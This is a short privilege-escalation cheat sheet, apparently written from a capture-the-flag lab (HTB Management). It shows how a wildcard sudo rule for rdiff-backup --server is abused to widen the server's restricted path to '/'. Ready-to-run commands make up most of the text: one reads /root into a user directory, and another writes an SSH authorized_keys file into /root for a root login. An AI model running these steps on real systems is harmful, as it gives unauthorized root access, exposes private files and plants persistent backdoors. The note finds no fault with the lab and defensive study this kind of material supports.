# sudo rdiff-backup `--server` restrict-path bypass → root

When `sudo -l` shows a restricted `rdiff-backup --server` rule ending in a wildcard, the wildcard lets you append flags; rdiff-backup (argparse) applies the **last** `--restrict-path` / `--restrict-mode`, so you re-widen the server's jail to `/`. A normal (non-sudo) rdiff-backup **client** then drives that root-level server over `--remote-schema` to read or write anywhere.

## The tell
```
(root) NOPASSWD: /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only *
```
`--server` = the backend of a client/server pair, reading the rdiff-backup protocol on stdin. `--restrict-path`/`--restrict-mode` are the jail. The trailing `*` = your injection point.

## Exploit (rdiff-backup 2.x — `{h}` placeholder)
2.x requires `{h}` in the remote-schema but `--server` rejects a trailing positional, so park `{h}` behind a shell comment.

**Read /root out (read-only override is enough to grab a flag):**
```bash
rdiff-backup \
  --remote-schema 'sh -c "sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path / # {h}"' \
  x::/root /tmp/rootloot
cat /tmp/rootloot/root.txt
```

**Write into /root (plant an SSH key / cron) — add read-write:**
```bash
mkdir -p /tmp/payload/.ssh && cat ~/.ssh/id_ed25519.pub > /tmp/payload/.ssh/authorized_keys
rdiff-backup \
  --remote-schema 'sh -c "sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path / --restrict-mode read-write # {h}"' \
  /tmp/payload/ x::/root/
ssh root@localhost
```

### Why it works
- sudo sees exactly `/usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path /` — the appended flag is matched by the rule's `*`; argparse takes the **last** value → jail becomes `/`.
- `# {h}` is a comment inside `sh -c`, so the `{h}`→host substitution rdiff-backup demands never reaches sudo.
- The client asks that root-side server for `/root`; data flows server→client into a dir you own.

## Version notes / snags
- **1.x**: placeholder is `%s`, not `{h}`.
- **`unrecognized arguments: x`** → drop `{h}` and use source `::/root` (empty host).
- **build rejects duplicate `--restrict-path`** → instead of widening path, widen mode (`--restrict-mode read-write`) and write a payload into the already-allowed path if that path is useful, or symlink-hop.
- Confirmed working on rdiff-backup **2.2.6** (HTB Management). Deprecation warnings on the old CLI are harmless.

## General principle
A "restricted" sudo command whose rule ends in `*` (or takes user-controlled args) is usually bypassable by appending options the tool re-parses last. Always read the *whole* sudoers line, then check the binary on GTFOBins for its `--server`/schema/`-o ProxyCommand`/`-exec` style escapes.
